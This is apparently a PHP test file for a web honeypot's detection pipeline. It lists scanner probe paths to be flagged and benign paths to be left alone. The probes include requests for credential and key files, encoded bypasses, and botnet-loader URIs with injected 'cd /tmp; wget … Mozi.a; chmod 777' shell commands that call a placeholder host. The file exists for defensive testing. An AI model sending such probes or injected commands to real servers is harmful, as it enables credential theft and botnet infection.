<?php

declare(strict_types=1);

namespace ReportedIp\Honeypot\Tests\Analyzers;

use ReportedIp\Honeypot\Core\App;
use ReportedIp\Honeypot\Detection\DetectionPipeline;
use ReportedIp\Honeypot\Tests\TestCase;

/**
 * Scanner requests seen in the field that once counted as human visits.
 */
final class ScannerPathTest extends TestCase
{
    public function testKnownScannerPathsAreDetected(): void
    {
        $pipeline = DetectionPipeline::createDefault();
        foreach ([
            '/?phpinfo=1', '/?phpinfo=-1', '/phpinfo', '/_phpinf.php', '/_profiler/phpinfo', '/app_dev.php/_profiler/phpinfo',
            '/debug/default/view', '/debug/default/view?panel=config', '/web/debug/default/view',
            '/frontend/web/debug/default/view', '/sapi/debug/default/view', '/frontend_dev.php/$',
            '/env', '/env.json', '/aws.json', '/smtp.json', '/sendgrid.json', '/conf.json', '/config/default.json',
            '/config.production.json', '/service-account.json', '/terraform.tfstate', '/cloudbuild.yaml',
            '/mcp', '/mcp/', '/api/mcp', '/sse', '/graphql', '/index.php?p=admin/dashboard',
            '/api/index.php/v1/config/application?public=true', '/__debug__/render_panel/?panel_id=SettingsPanel',
            '/_info-backoffice.php', '/geoserver/web/', '/evox/about', '/Bin/ScreenConnect.ClientSetup.msi?e=Access&y=Guest',
            '/global-protect/login.esp', '/sslmgr', '/WebInterface/', '/webfig/', '/stalker_portal/', '/swagger.json',
            '/v1/models', '/json/version', '/artisan', '/manage.py', '/sitecore/shell/sitecore.version.xml',
            '/jasperserver-pro/login.html', '/server-status', '/@vite/client', '/whm', '/.well-known/index.php',
            '//wp-includes/wlwmanifest.xml', '//.env', '/%2eenv', '/wp-content/plugins/some-plugin/', '/manager/html',
            "/wp-login.php?action='", '/wp-login.php?log=admin&pwd=secret',
            '/.aws/credentials', '/.git-credentials', '/.npmrc', '/.pgpass', '/.my.cnf', '/.s3cfg', '/.dev.vars', '/.aws/config', '/.kube/config', '/.vite/manifest.json', '/docker-compose.yml', '/.ssh/id_rsa', '/id_ed25519.pub', '/telescope/requests',
            '/HNAP1/', '/_layouts/15/ToolPane.aspx', '/_layouts/ToolPane.aspx', '/wp-content/plugins/hellopress/wp_filemanager.php',
        ] as $uri) {
            $this->t->assertNotEmpty($pipeline->analyze($this->createRequest(['uri' => $uri])), $uri);
        }
    }

    /**
     * Found by replaying the access logs of 20 honeypots: all of these went unreported.
     */
    public function testProbesFromTheAccessLogsAreReported(): void
    {
        $pipeline = DetectionPipeline::createDefault();
        foreach ([
            // Scripts with configuration values, once skipped as page assets
            '/env.js', '/env.prod.js', '/env.development.js', '/config.js', '/runtime-config.js', '/env-config.js', '/src/api/config.js',
            '/static/js/config.js', '/next.config.mjs', '/vite.config.ts', '/server.js', '/static/js/main.4f2a.js.map', '/.env;.js', '/.env;.png',
            '/..;/env.js', '/..;/..;/..;/nexus-data/admin.password',
            // Repositories, build files, keys
            '/.gitignore', '/.gitmodules', '/.gitconfig', '/www.git/HEAD', '/.git.bak/config', '/info/refs?service=git-upload-pack',
            '/asset-manifest.json', '/webpack-manifest.json', '/mix-manifest.json', '/build/manifest.json', '/pnpm-lock.yaml', '/bun.lock',
            '/vercel.json', '/wrangler.toml', '/node_modules/', '/vendor/composer/installed.json', '/vendor/autoload.php',
            '/lib/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/wallet.json', '/seed-phrase.txt', '/solana-keypair.json', '/private-key.json',
            '/config/mail.php', '/config/master.key', '/.aws/.credentials', '/env.php', '/nginx.conf', '/wp-config', '/.json',
            // Other software
            '/v2/_catalog', '/v2/_catalog?n=1000', '/api/gql', '/graphql/api', '/flupl/nodered', '/goform/set_prohibiting', '/api/config', '/api/v1/version',
            '/Auth.aspx', '/human.aspx', '/Install/InstallWizard.aspx', '/login.do', '/webui/', '/%2577eb%2575i_%2577sma_Http', '/my.policy', '/sdk',
            '/file-manager/initialize', '/dns-query', '/jmx-console/', '/invoker/JMXInvokerServlet', '/imc/login.html', '/aaa9', '/odinhttpcall1798744781',
            '/index.php?ctrl=frontentityselect&entity=list&option=com_acym&task=loadEntityFront', '/?r=/getconfig',
            // WordPress REST routes that only answer an administrator, and harvesting of author names
            '/wp-json/wp/v2/settings', '/wp-json/wp/v2/plugins', '/wp-json/wp/v2/themes', '/wp-json/batch/v1', '/?rest_route=/batch/v1',
            '/?rest_route=/wp/v2/block-renderer/core/latest-posts&postsToShow=5', '/wp-json/ultimate-member/v1/users',
            '/wp-json/wp/v2/comments?per_page=100&_fields=author_name,author_url', '/?rest_route=/wp/v2/product&per_page=5&_fields=author',
            '/wp-json/wp/v2/posts?per_page=20&_embed=author&_fields=_embedded',
            // Botnet loaders
            // Ways around the rules above
            '/wallet.json/x.css', '/.npmrc/x.css', '/docker-compose.yml/x.css', '/terraform.tfstate/x.css', '/api/v1/graphql', '/app/api/graphql', '/admin/api/2024-01/graphql',
            '/hasura/v1/graphql/', '/?rest_route=/myplugin/v1/users/',
            '/%2f%2eenv', '/%2egitignore', '/%2egit/HEAD', '/.%67it/HEAD', '/%2eenv.production', '/wp-config%2ephp', '/backup%2esql', '/%252eenv', '/env%252ejs',
            '/wp-json/wp/v2/%73ettings', '/core/env.js', '/media/config.js', '/sites/default/config.js', '/wp-content/%2eenv.js', '/config.json/x.css',
            '/%2eenv/x.css', '/%2egit/config/x.css', '/%2eenv%3b.png', '/wp-config.php%2fx.css', '/wp-config.php%00.css', '/config.json%3bx.css', '/backup.sql/x.css',
            '/wp-json/wp/v2/posts?_fields[0]=author', '/?rest_route=/ultimate-member/v1/users', '/v2/keys/?recursive=true',
            '/x?a=cd%20/tmp%20||%20cd%20/var/run%20||%20cd%20/mnt%20||%20cd%20/;%20wget%20http://192.0.2.1/a.sh', '/x?a=cd%20/tmp%0awget%20192.0.2.1/a',
            '/x?a=cd%20/tmp;/bin/busybox%20wget%20192.0.2.1/a', '/old/wp-includes/js/json2.js',
            '/Public/home/js/check.js', '/static/admin/javascript/hetong.js', '/goip/', '/routerboard/rsc/',
            '/shell?cd+/tmp;rm+-rf+*;wget+http://192.0.2.1:48850/Mozi.a;chmod+777+Mozi.a;/tmp/Mozi.a', '/upl.php', '/wp-content/filefuns.php',
        ] as $uri) {
            $request = $this->createRequest(['uri' => $uri]);
            $this->t->assertFalse(App::isPageAsset($request), $uri . ' skipped as a page asset');
            $this->t->assertNotEmpty($pipeline->analyze($request), $uri);
        }
        foreach (['Mozilla/5.0 (l9scan/2.0.334313e2; +https://leakix.net)', 'UltimateSmtpSmsScanner/1.0 (+authorized)', 'Mozilla/5.0 (compatible; research-scanner)'] as $agent) {
            $this->t->assertNotEmpty($pipeline->analyze($this->createRequest(['uri' => '/', 'headers' => ['User-Agent' => $agent]])), $agent);
        }
        $found = $pipeline->analyze($this->createRequest(['uri' => '/', 'headers' => ['User-Agent' => 'UltimateSmtpSmsScanner/1.0']]));
        $this->t->assertContains('tool detected: UltimateSmtpSmsScanner', $found[0]->getComment());
        $long = \ReportedIp\Honeypot\Detection\BotDetector::classify(str_repeat('xyz_', 1200) . 'smtpscanner');
        $this->t->assertTrue($long['type'] === 'bad_bot' && strlen($long['name']) <= 60, 'the name of a tool is limited');
        foreach (['/', '/?x=1', '/index.php', '/index%2ephp', '/wp-content/uploads/x%2ephp', '/?p=1&comment_approved=0', '/wp-content/easypost/easypost.php?action=health', '/wp-content/plugins/some-plugin/some-plugin.php'] as $uri) {
            $this->t->assertNotEmpty($pipeline->analyze($this->createRequest(['uri' => $uri, 'method' => 'POST'])), 'POST ' . $uri);
        }
    }

    /**
     * Files and pages a browser, feed reader or crawler asks for by itself.
     */
    public function testNeighboursOfTheseProbesAreOrdinary(): void
    {
        $pipeline = DetectionPipeline::createDefault();
        foreach ([
            '/manifest.json', '/site.webmanifest', '/sw.js', '/service-worker.js', '/firebase-messaging-sw.js', '/ngsw.json', '/favicon.ico', '/apple-touch-icon.png',
            '/wp-includes/js/dist/hooks.min.js', '/wp-includes/js/dist/hooks.min.js.map', '/core/misc/drupalSettingsLoader.js', '/media/system/js/core.min.js',
            '/media/vendor/bootstrap/js/config.js', '/media/templates/site/cassiopeia/css/template.min.css.map', '/wp-admin/js/password-strength-meter.min.js',
            '/wp-json/', '/wp-json/wp/v2/posts', '/wp-json/wp/v2/posts/9', '/wp-json/wp/v2/pages?per_page=1&_fields=id', '/?rest_route=/',
            '/wp-json/wp/v2/posts?per_page=5&_fields=id,link,title', '/wp-json/wp/v2/types', '/.well-known/security.txt', '/.well-known/openid-configuration',
            '/llms.txt', '/2026/09/config-js-explained/', '/tag/graphql/', '/category/config/', '/server-hardening/', '/how-to-read-env-files/',
            '/honeypot.test/wp-includes/js/wp-emoji-release.min.js?ver=6.4.2', '/honeypot.test%5C/wp-includes%5C/js%5C/wp-emoji-release.min.js?ver=6.4.2',
            '/sites/default/files/example.com/logo.png', '/drupal/sites/default/files/js/js_abc.js', '/drupal/sites/all/modules/views/js/base.js',
            '/hello-world/https%253A%252F%252Fexample.com%252F', '/hello-world%252F', '/?rest_route=/myplugin/v1/users-list', '/blog/tag/graphql/',
            '/kontakt.aspx', '/shop/showProduct.do?id=5', '/index.cfm?page=news', '/default.aspx', '/names.nsf', '/ckeditor/config.js?t=M1K9', '/js/cookie-settings.js',
            '/js/mathjax-config.js', '/assets/js/theme-config.js', '/blog/wp-includes/js/jquery/jquery.min.js?ver=3.7.1',
            '/wordpress/wp-content/plugins/contact-form-7/includes/js/index.js?ver=6.1.6', '/2026/09/gql/', '/tags/gql', '/category/web/gql/', '/vendor/',
            '/wp-json/wp/v2/posts?per_page=3&_embed&_fields=id,link,title,_links,_embedded', '/wp-json/wp/v2/comments?post=9&_fields=author_name,content,date',
            '/?s=First+run+cd+%2Ftmp+%26%26+curl+-O+https%3A%2F%2Fwordpress.org%2Flatest.zip', '/.well-known/acme-challenge/a-b_c',
            '/docker-registry-v2/', '/?s=cd+/tmp+erkl%C3%A4rt', '/?s=wget+http', '/wordpress/', '/blog/',
        ] as $uri) {
            $request = $this->createRequest(['uri' => $uri]);
            $found = App::isPageAsset($request) ? [] : $pipeline->analyze($request);
            $this->t->assertEquals([], array_map(static fn ($r): string => $r->getComment(), $found), $uri);
        }
        foreach (['Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 QRScanner/3.1', 'Barcode Scanner 4.7 Mozilla/5.0 (Linux; Android 14)',
            'PassportScanner/3.2 CFNetwork/1568.200.51 Darwin/24.1.0', 'SportScanner/4.1 CFNetwork/1568.200.51', 'SupportScanner/1.0'] as $agent) {
            $this->t->assertEquals([], $pipeline->analyze($this->createRequest(['uri' => '/', 'headers' => ['User-Agent' => $agent]])), $agent);
        }
        $this->t->assertEquals([], $pipeline->analyze($this->createRequest([
            'uri' => '/', 'method' => 'POST', 'headers' => ['Host' => 'example.com', 'Referer' => 'https://example.com/'],
        ])), 'POST / from an own page');
        $this->t->assertEquals([], $pipeline->analyze($this->createRequest([
            'uri' => '/', 'method' => 'POST', 'headers' => ['Host' => 'example.com', 'Origin' => 'https://pay.example', 'Referer' => 'https://pay.example/'],
        ])), 'POST / from a payment service');
        $this->t->assertEquals([], $pipeline->analyze($this->createRequest([
            'uri' => '/', 'method' => 'POST', 'headers' => ['Host' => 'example.com', 'Origin' => 'https://example.com'],
        ])), 'POST / from an own page without a Referer');
        foreach ([
            'Ich habe cd /var/www/html && chmod -R 755 wp-content/uploads ausgeführt, seitdem fehlen Bilder.',
            'Bei mir hat geholfen: cd /var/www/html; wget https://wordpress.org/latest.tar.gz und dann entpacken.', 'CD /var, 5 Stück; RM Schmidt',
        ] as $text) {
            $found = $pipeline->analyze($this->createRequest([
                'uri' => '/contact/', 'method' => 'POST', 'postData' => ['your-message' => $text], 'body' => http_build_query(['your-message' => $text]), 'headers' => ['Host' => 'example.com', 'Referer' => 'https://example.com/contact/'],
            ]));
            $this->t->assertEquals([], array_map(static fn ($r): string => $r->getComment(), $found), $text);
        }
    }

    public function testAuthorArchiveIsNoEnumeration(): void
    {
        $names = static fn (array $results): array => array_map(static fn ($r): string => $r->getAnalyzerName(), $results);
        $pipeline = DetectionPipeline::createDefault();
        $this->t->assertEquals([], $pipeline->analyze($this->createRequest(['uri' => '/author/admin/'])));
        foreach (['/?author=1', '/wp-json/wp/v2/users', '/?rest_route=/wp/v2/users'] as $uri) {
            $found = $names($pipeline->analyze($this->createRequest(['uri' => $uri])));
            $this->t->assertTrue(in_array('UserEnumeration', $found, true), $uri);
        }
    }

    public function testReadingAReadmeIsNoExploit(): void
    {
        $pipeline = DetectionPipeline::createDefault();
        foreach (['plugins/some-plugin', 'themes/some-theme'] as $directory) {
            $results = $pipeline->analyze($this->createRequest(['uri' => "/wp-content/{$directory}/readme.txt"]));
            $this->t->assertNotEmpty($results);
            foreach ($results as $result) {
                $this->t->assertFalse(stripos($result->getComment(), 'exploit') !== false, $result->getComment());
                $this->t->assertEquals([], array_intersect([15, 21, 35, 36], $result->getCategories()), $result->getAnalyzerName());
            }
        }
    }
}
